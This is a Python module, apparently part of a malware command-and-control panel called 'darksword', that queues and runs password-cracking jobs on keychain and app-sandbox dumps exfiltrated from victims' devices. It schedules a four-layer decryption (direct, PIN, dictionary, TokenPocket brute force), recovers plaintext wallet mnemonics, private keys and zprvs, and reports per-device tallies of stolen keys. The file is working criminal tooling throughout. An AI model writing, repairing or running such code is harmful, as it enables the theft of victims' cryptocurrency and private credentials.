#!/usr/bin/env python3
"""回传钱包解密（war）模块 —— 把 C2 回传的 keychain dump 跑四层解密。

被 dc_gateway.py 加载，网关已做过主面板 JWT 校验，这里不再重复鉴权。

目录约定
    /opt/darksword/war/crack/        解密器源码（只读）
    /opt/darksword/war/jobs/<id>/    每个任务独立目录：input / 日志 / 结果
    /opt/darksword/war/dict.txt      全局字典（每行一个候选密码）

每个任务用独立子进程跑（进程组隔离，可整组 kill 取消），并发上限可配。
"""
import json
import os
import re
import shutil
import signal
import subprocess
import threading
import time
import uuid
from pathlib import Path

WAR_DIR = Path(os.getenv("WAR_DIR") or "/opt/darksword/war")
CRACK_DIR = WAR_DIR / "crack"
JOBS_DIR = WAR_DIR / "jobs"
DICT_PATH = WAR_DIR / "dict.txt"
PYBIN = os.getenv("WAR_PYBIN") or "/opt/darksword/venv/bin/python"
MAX_CONCURRENT = int(os.getenv("WAR_MAX_CONCURRENT") or 2)
MAX_UPLOAD = int(os.getenv("WAR_MAX_UPLOAD") or 64 * 1024 * 1024)
DEFAULT_WORKERS = int(os.getenv("WAR_WORKERS") or 2)

# job 目录里要跟着跑的源码文件（同名硬链接，避免 __file__ 解析到共享目录）
SRC_FILES = (
    "main.py", "wallet_password.py", "decrypt_war.py", "derive_wallets.py",
    "crack_common.py", "crack_digit.py", "crack_kbd.py", "crack_long.py",
    "gpu_pbkdf2.py", "requirements.txt",
)

RUNNER = r'''# -*- coding: utf-8 -*-
"""任务执行器：复用解密器自己的 pipeline，只把开关调成服务模式。"""
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)

import main as M  # noqa: E402

M.TP_BRUTE = os.environ.get("WAR_TP_BRUTE") == "1"
workers = int(os.environ.get("WAR_WORKERS") or "2")
target = sys.argv[1]

dict_passwords = M.load_dict_passwords()
print("[*] 服务模式：进程 %d，字典 %d 条，TokenPocket 穷举 %s"
      % (workers, len(dict_passwords), "开" if M.TP_BRUTE else "关"), flush=True)
M.process_file(target, workers, False, dict_passwords)
'''

# 阶段解析：日志里出现某句就代表进到哪一层
STAGE_RULES = (
    ("[*] 第一层", "direct", 30),
    ("[*] 第二层", "pin", 45),
    ("[*] 第三层", "dict", 65),
    ("[*] 第四层", "tp", 70),
    ("[*] 共解出", "finish", 96),
)

STATUS_TEXT = {
    "queued": "排队中",
    "running": "解密中",
    "done": "已完成",
    "failed": "失败",
    "cancelled": "已取消",
}

_lock = threading.RLock()
_supervisor = {"thread": None}
_procs = {}


# ───────────────────────────── 基础工具 ─────────────────────────────
def _ensure_dirs():
    for d in (WAR_DIR, JOBS_DIR, CRACK_DIR):
        d.mkdir(parents=True, exist_ok=True)
        try:
            os.chmod(d, 0o700)          # 结果里有明文助记词，目录只给 root
        except Exception:
            pass
    if not DICT_PATH.exists():
        DICT_PATH.write_text("", encoding="utf-8")


def _job_dir(job_id):
    return JOBS_DIR / job_id


def _read_meta(job_id):
    path = _job_dir(job_id) / "meta.json"
    if not path.exists():
        return None
    try:
        return json.loads(path.read_text(encoding="utf-8"))
    except Exception:
        return None


def _write_meta(meta):
    path = _job_dir(meta["id"]) / "meta.json"
    tmp = path.with_suffix(".tmp")
    tmp.write_text(json.dumps(meta, ensure_ascii=False, indent=2), encoding="utf-8")
    tmp.replace(path)
    return meta


def _pid_alive(pid):
    if not pid:
        return False
    try:
        os.kill(int(pid), 0)
        return True
    except ProcessLookupError:
        return False
    except PermissionError:
        return True
    except Exception:
        return False


def _kill_group(pid):
    try:
        os.killpg(os.getpgid(int(pid)), signal.SIGTERM)
    except Exception:
        pass
    for _ in range(20):
        if not _pid_alive(pid):
            return
        time.sleep(0.2)
    try:
        os.killpg(os.getpgid(int(pid)), signal.SIGKILL)
    except Exception:
        pass


def _safe_name(name, fallback="input"):
    name = os.path.basename(str(name or "")).strip() or fallback
    name = re.sub(r"[^\w\u4e00-\u9fa5.\-]+", "_", name)
    return name[:96] or fallback


# ───────────────────────────── 载荷解析 ─────────────────────────────
def _load_json_text(text):
    try:
        return json.loads(text)
    except Exception:
        pass
    start = text.find("{")
    end = text.rfind("}")
    if start >= 0 and end > start:
        try:
            return json.loads(text[start:end + 1])
        except Exception:
            return None
    return None


def _sniff_device(obj):
    """回传 JSON 自带的设备标识（真实字段，不强造）。"""
    if not isinstance(obj, dict):
        return ""
    for key in ("device_uuid", "uuid", "udid", "device_id", "serial", "serial_number"):
        v = obj.get(key)
        if isinstance(v, str) and v.strip():
            return v.strip()
    return ""


def _count_items(entry):
    """{mnemonics, privateKeys, zprvs} -> (助记词, 私钥, zprv)"""
    def n(key):
        v = entry.get(key) if isinstance(entry, dict) else None
        return len(v) if isinstance(v, list) else 0
    return n("mnemonics"), n("privateKeys"), n("zprvs")


# ───────────────────────────── 任务创建 ─────────────────────────────
def create_job(body):
    """body: {name?, filename?, content, encoding?, device_uuid?, deep?}"""
    content = body.get("content")
    if content is None:
        raise ValueError("没有收到回传数据")
    encoding = (body.get("encoding") or "text").lower()
    if encoding == "base64":
        import base64
        try:
            raw = base64.b64decode(content, validate=False)
        except Exception:
            raise ValueError("回传数据解码失败")
    else:
        raw = str(content).encode("utf-8") if isinstance(content, str) else bytes(content)

    if not raw:
        raise ValueError("回传数据为空")
    if len(raw) > MAX_UPLOAD:
        raise ValueError("回传数据超过 %d MB 上限" % (MAX_UPLOAD // 1024 // 1024))

    text = raw.decode("utf-8", errors="replace")
    payload = _load_json_text(text)
    if payload is None:
        raise ValueError("回传数据不是可解析的 JSON（需要 keychain dump 原文）")
    if not isinstance(payload, dict) or not (payload.get("keychain") or payload.get("sandbox")):
        raise ValueError("JSON 里没有 keychain / sandbox 字段，不是回传数据")

    _ensure_dirs()
    job_id = time.strftime("%Y%m%d-%H%M%S") + "-" + uuid.uuid4().hex[:6]
    jdir = _job_dir(job_id)
    jdir.mkdir(parents=True, exist_ok=True)
    try:
        os.chmod(jdir, 0o700)
    except Exception:
        pass

    filename = _safe_name(body.get("filename") or "war_payload.json")
    if not filename.lower().endswith((".json", ".bin", ".txt")):
        filename += ".json"
    (jdir / filename).write_bytes(raw)

    for src in SRC_FILES:
        s = CRACK_DIR / src
        if not s.exists():
            continue
        dst = jdir / src
        try:
            os.link(s, dst)
        except OSError:
            shutil.copy2(s, dst)
    (jdir / "run_job.py").write_text(RUNNER, encoding="utf-8")

    dict_lines = _dict_lines()
    (jdir / "passwords.txt").write_text("\n".join(dict_lines), encoding="utf-8")

    device = str(body.get("device_uuid") or "").strip() or _sniff_device(payload)
    merged = dict(payload.get("sandbox") or {})
    meta = {
        "id": job_id,
        "name": str(body.get("name") or "")[:80] or os.path.splitext(filename)[0],
        "file": filename,
        "size": len(raw),
        "device_uuid": device,
        "command_id": str(payload.get("command_id") or ""),
        "keychain_items": len(payload.get("keychain") or []),
        "sandbox_apps": sorted(merged.keys()),
        "status": "queued",
        "deep": bool(body.get("deep")),
        "workers": DEFAULT_WORKERS,
        "stage": "queued",
        "progress": 3,
        "created": time.time(),
        "started": None,
        "finished": None,
        "pid": None,
        "error": "",
        "wallets": [],
        "hit": [],
        "counts": {"mnemonics": 0, "privateKeys": 0, "zprvs": 0, "wallets": 0},
    }
    _write_meta(meta)
    _ensure_supervisor()
    return meta


# ───────────────────────────── 进程调度 ─────────────────────────────
def _start_job(meta):
    jdir = _job_dir(meta["id"])
    log_path = jdir / "run.log"
    env = dict(os.environ)
    env["WAR_WORKERS"] = str(meta.get("workers") or DEFAULT_WORKERS)
    env["WAR_TP_BRUTE"] = "1" if meta.get("deep") else "0"
    env["PYTHONUNBUFFERED"] = "1"
    logf = open(log_path, "ab", buffering=0)
    logf.write(("\n===== %s 任务启动 =====\n" % time.strftime("%Y-%m-%d %H:%M:%S")).encode())
    proc = subprocess.Popen(
        [PYBIN, "run_job.py", meta["file"]],
        cwd=str(jdir), stdout=logf, stderr=subprocess.STDOUT,
        start_new_session=True, env=env, close_fds=True,
    )
    _procs[meta["id"]] = (proc, logf)
    meta.update({"status": "running", "started": time.time(), "pid": proc.pid,
                 "stage": "scan", "progress": 8})
    _write_meta(meta)
    return meta


def _parse_log(job_id, meta):
    """从日志尾部解析阶段 / 钱包清单 / 进度。"""
    log_path = _job_dir(job_id) / "run.log"
    if not log_path.exists():
        return meta
    try:
        data = log_path.read_text(encoding="utf-8", errors="replace")
    except Exception:
        return meta
    tail = data[-40000:]
    for line in tail.splitlines():
        if "识别到钱包:" in line:
            listed = line.split("识别到钱包:", 1)[1].strip()
            if listed and "（无）" not in listed:
                meta["wallets"] = [w.strip() for w in listed.split(",") if w.strip()]
    best = (0, "scan")
    for needle, stage, pct in STAGE_RULES:
        if needle in tail:
            if pct >= best[0]:
                best = (pct, stage)
    if best[0] > int(meta.get("progress") or 0):
        meta["progress"] = best[0]
        meta["stage"] = best[1]
    return meta


def _harden(jdir):
    """结果文件收紧到 600：里面是明文助记词。"""
    for f in jdir.iterdir():
        if f.is_file():
            try:
                os.chmod(f, 0o600)
            except Exception:
                pass


def _finish_job(meta, code):
    meta = _parse_log(meta["id"], meta)   # 收尾前再解析一次，避免快任务漏掉钱包清单
    jdir = _job_dir(meta["id"])
    result = None
    for f in jdir.glob("decrypted_*.json"):
        try:
            result = json.loads(f.read_text(encoding="utf-8"))
            break
        except Exception:
            continue
    if result:
        hit = sorted((result.get("export") or {}).keys())
        counts = {"mnemonics": 0, "privateKeys": 0, "zprvs": 0, "wallets": len(hit)}
        for entry in (result.get("export") or {}).values():
            m, p, z = _count_items(entry)
            counts["mnemonics"] += m
            counts["privateKeys"] += p
            counts["zprvs"] += z
        meta.update({
            "status": "done", "stage": "done", "progress": 100,
            "finished": time.time(), "hit": hit, "counts": counts, "error": "",
        })
    elif meta.get("status") == "cancelled":
        meta.update({"finished": time.time(), "stage": "cancelled"})
        if result:
            meta["hit"] = sorted((result.get("export") or {}).keys())
    else:
        meta.update({
            "status": "failed", "finished": time.time(),
            "stage": "failed", "progress": 100,
            "error": "解密进程异常退出（退出码 %s），详见运行日志" % code,
        })
    meta["pid"] = None
    _harden(jdir)
    return _write_meta(meta)


def _supervise_once():
    if not JOBS_DIR.exists():
        return
    running = 0
    queued = []
    for jdir in sorted(JOBS_DIR.iterdir()):
        if not jdir.is_dir():
            continue
        meta = _read_meta(jdir.name)
        if not meta:
            continue
        st = meta.get("status")
        if st == "running":
            proc, logf = _procs.get(meta["id"], (None, None))
            if proc is not None:
                code = proc.poll()
                if code is None:
                    meta = _parse_log(meta["id"], meta)
                    _write_meta(meta)
                    running += 1
                    continue
                try:
                    logf.close()
                except Exception:
                    pass
                _procs.pop(meta["id"], None)
                _finish_job(meta, code)
                continue
            # 网关重启后遗留的 running 任务
            if _pid_alive(meta.get("pid")):
                running += 1
                continue
            _finish_job(meta, -1)
        elif st == "queued":
            queued.append(meta)
    for meta in queued:
        if running >= MAX_CONCURRENT:
            break
        _start_job(meta)
        running += 1


def _supervisor_loop():
    while True:
        try:
            with _lock:
                _supervise_once()
        except Exception:
            pass
        time.sleep(2)


def _ensure_supervisor():
    with _lock:
        t = _supervisor.get("thread")
        if t and t.is_alive():
            return
        th = threading.Thread(target=_supervisor_loop, name="war-supervisor", daemon=True)
        _supervisor["thread"] = th
        th.start()


# ───────────────────────────── 对外接口 ─────────────────────────────
def list_jobs(params):
    _ensure_dirs()
    _ensure_supervisor()
    with _lock:
        _supervise_once()
    items = []
    for jdir in sorted(JOBS_DIR.iterdir(), key=lambda p: p.name, reverse=True):
        if not jdir.is_dir():
            continue
        meta = _read_meta(jdir.name)
        if not meta:
            continue
        q = (params.get("q") or "").strip().lower()
        device = (params.get("device_uuid") or "").strip()
        status = (params.get("status") or "").strip()
        if device and meta.get("device_uuid") != device:
            continue
        if status and meta.get("status") != status:
            continue
        if q:
            blob = " ".join([meta.get("name", ""), meta.get("file", ""),
                             meta.get("device_uuid", ""), " ".join(meta.get("wallets") or [])]).lower()
            if q not in blob:
                continue
        counts = meta.get("counts") or {}
        items.append({
            "id": meta["id"],
            "name": meta.get("name"),
            "file": meta.get("file"),
            "size": meta.get("size"),
            "device_uuid": meta.get("device_uuid"),
            "status": meta.get("status"),
            "status_text": STATUS_TEXT.get(meta.get("status"), meta.get("status")),
            "stage": meta.get("stage"),
            "progress": meta.get("progress") or 0,
            "wallets": meta.get("wallets") or [],
            "hit": meta.get("hit") or [],
            "counts": counts,
            "deep": bool(meta.get("deep")),
            "created": meta.get("created"),
            "elapsed": (meta.get("finished") or time.time()) - (meta.get("started") or meta.get("created") or time.time()),
            "error": meta.get("error") or "",
        })
    total = len(items)
    try:
        page = max(1, int(params.get("page") or 1))
        size = min(100, max(1, int(params.get("size") or 20)))
    except Exception:
        page, size = 1, 20
    start = (page - 1) * size
    page_items = items[start:start + size]
    stats = {
        "jobs": total,
        "running": sum(1 for i in items if i["status"] == "running"),
        "queued": sum(1 for i in items if i["status"] == "queued"),
        "done": sum(1 for i in items if i["status"] == "done"),
        "failed": sum(1 for i in items if i["status"] == "failed"),
        "wallets_hit": sum(len(i["hit"]) for i in items),
        "mnemonics": sum(int(i["counts"].get("mnemonics") or 0) for i in items),
        "private_keys": sum(int(i["counts"].get("privateKeys") or 0) for i in items),
        "zprvs": sum(int(i["counts"].get("zprvs") or 0) for i in items),
    }
    return {"list": page_items, "total": total, "page": page, "size": size, "stats": stats}


def job_detail(job_id):
    _ensure_dirs()
    _ensure_supervisor()
    meta = _read_meta(job_id)
    if not meta:
        raise LookupError("任务不存在")
    with _lock:
        _supervise_once()
    meta = _read_meta(job_id) or meta
    jdir = _job_dir(job_id)

    result = None
    for f in jdir.glob("decrypted_*.json"):
        try:
            result = json.loads(f.read_text(encoding="utf-8"))
            break
        except Exception:
            continue

    layers = {"direct": {}, "pin": {}, "dict": {}, "tp_brute": {}}
    wallets = []
    if result:
        for layer in layers:
            for wallet, entry in (result.get(layer) or {}).items():
                if not entry:
                    continue
                body = entry.get("entry") if layer != "direct" else entry
                pw = entry.get("password") if layer != "direct" else None
                m, p, z = _count_items(body or {})
                layers[layer][wallet] = {
                    "password": pw,
                    "mnemonics": m, "privateKeys": p, "zprvs": z,
                    "status": (body or {}).get("status") or "",
                }
        for wallet, entry in (result.get("export") or {}).items():
            m, p, z = _count_items(entry)
            wallets.append({
                "wallet": wallet,
                "mnemonics": (entry.get("mnemonics") or []),
                "privateKeys": (entry.get("privateKeys") or []),
                "zprvs": (entry.get("zprvs") or []),
                "counts": {"mnemonics": m, "privateKeys": p, "zprvs": z},
            })
        wallets.sort(key=lambda w: (-(w["counts"]["mnemonics"] + w["counts"]["privateKeys"] + w["counts"]["zprvs"]), w["wallet"]))

    log_path = jdir / "run.log"
    log_text = ""
    if log_path.exists():
        try:
            raw = log_path.read_text(encoding="utf-8", errors="replace")
            log_text = raw[-24000:]
        except Exception:
            log_text = ""

    meta = dict(meta)
    meta["status_text"] = STATUS_TEXT.get(meta.get("status"), meta.get("status"))
    meta["elapsed"] = (meta.get("finished") or time.time()) - (meta.get("started") or meta.get("created") or time.time())
    meta["layers"] = layers
    meta["results"] = wallets
    meta["reported_wallets"] = (result or {}).get("wallets") or []
    meta["log"] = log_text
    return meta


def cancel_job(job_id):
    meta = _read_meta(job_id)
    if not meta:
        raise LookupError("任务不存在")
    if meta.get("status") not in ("running", "queued"):
        return {"ok": True, "status": meta.get("status")}
    meta["status"] = "cancelled"
    meta["stage"] = "cancelled"
    _write_meta(meta)
    pid = meta.get("pid")
    if pid and _pid_alive(pid):
        _kill_group(pid)
    proc, logf = _procs.pop(job_id, (None, None))
    try:
        if logf:
            logf.close()
    except Exception:
        pass
    return {"ok": True, "status": "cancelled"}


def delete_job(job_id):
    meta = _read_meta(job_id)
    if not meta:
        raise LookupError("任务不存在")
    if meta.get("status") == "running":
        cancel_job(job_id)
        time.sleep(0.5)
    shutil.rmtree(_job_dir(job_id), ignore_errors=True)
    _procs.pop(job_id, None)
    return {"ok": True}


def _dict_lines():
    """真实候选密码：去掉空行和 # 注释行。"""
    if not DICT_PATH.exists():
        return []
    return [ln.strip() for ln in DICT_PATH.read_text(encoding="utf-8", errors="replace").splitlines()
            if ln.strip() and not ln.strip().startswith("#")]


def get_dict():
    _ensure_dirs()
    lines = _dict_lines()
    return {"count": len(lines), "preview": lines}


def set_dict(lines):
    _ensure_dirs()
    clean = []
    for ln in (lines or []):
        ln = str(ln).strip()
        if ln and not ln.startswith("#") and ln not in clean:
            clean.append(ln)
    DICT_PATH.write_text("\n".join(clean) + ("\n" if clean else ""), encoding="utf-8")
    return {"count": len(clean)}


def stats():
    return list_jobs({"page": 1, "size": 1})["stats"]
